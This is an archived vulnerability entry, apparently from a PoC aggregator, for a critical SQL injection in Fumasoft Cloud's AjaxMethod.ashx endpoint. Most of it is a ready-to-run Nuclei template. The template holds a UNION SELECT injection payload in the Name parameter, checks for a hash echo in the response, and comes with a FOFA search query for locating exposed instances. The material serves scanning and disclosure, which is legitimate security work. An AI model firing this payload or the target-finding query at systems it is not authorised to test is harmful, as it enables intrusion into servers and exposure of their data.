---
title: 'fumasoft-sqli: Fumasoft Cloud - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Fumasoft Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fumasoft-sqli.yaml
biupoc_url: https://poc.biu.life/ti/ekk_O3gky7c6-ZBC_j0VgZgI5Z63tJDG3ouk7EtejUDoZxzrykuH2CgDya4jboJXvJ8n9YJoaJhxHYF0i0iM
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/fumasoft-sqli.yaml
- https://s4e.io/tools/fumasoft-cloud-sql-injection
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
---

# fumasoft-sqli: Fumasoft Cloud - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ekk_O3gky7c6-ZBC_j0VgZgI5Z63tJDG3ouk7EtejUDoZxzrykuH2CgDya4jboJXvJ8n9YJoaJhxHYF0i0iM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fumasoft Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is a SQL injection vulnerability in the AjaxMethod.ashx file of Fumasoft Cloud. Attackers can obtain server permissions through the vulnerability

## PoC

```yaml
id: fumasoft-sqli

info:
  name: Fumasoft Cloud - SQL Injection
  author: ritikchaddha
  severity: critical
  description: |
    There is a SQL injection vulnerability in the AjaxMethod.ashx file of Fumasoft Cloud. Attackers can obtain server permissions through the vulnerability
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-89
  metadata:
    max-request: 1
    verified: true
    fofa-query: title="Fumeng Cloud"
  tags: fumasoft,sqli,vuln

variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/Ajax/AjaxMethod.ashx?action=getEmpByname&Name=Y'+union+select+substring(sys.fn_sqlvarbasetostr(HASHBYTES('MD5','{{num}}')),3,32)--"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5(num)}}'

      - type: status
        status:
          - 500
# digest: 4a0a0047304502210089ca10e7e8608a38997b910961aa9ba4c2a2b920c313bb532da5201db0600a4602200b449463c27277796959d1ffb361bac7b16c1a48a613e14e8dfc1452bed4a042:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fumasoft-sqli-fumasoft-cloud-sql-injection.yaml`](../../pocs/2025/2025_fumasoft-sqli-fumasoft-cloud-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fumasoft-sqli.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/fumasoft-sqli.yaml
- https://s4e.io/tools/fumasoft-cloud-sql-injection
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
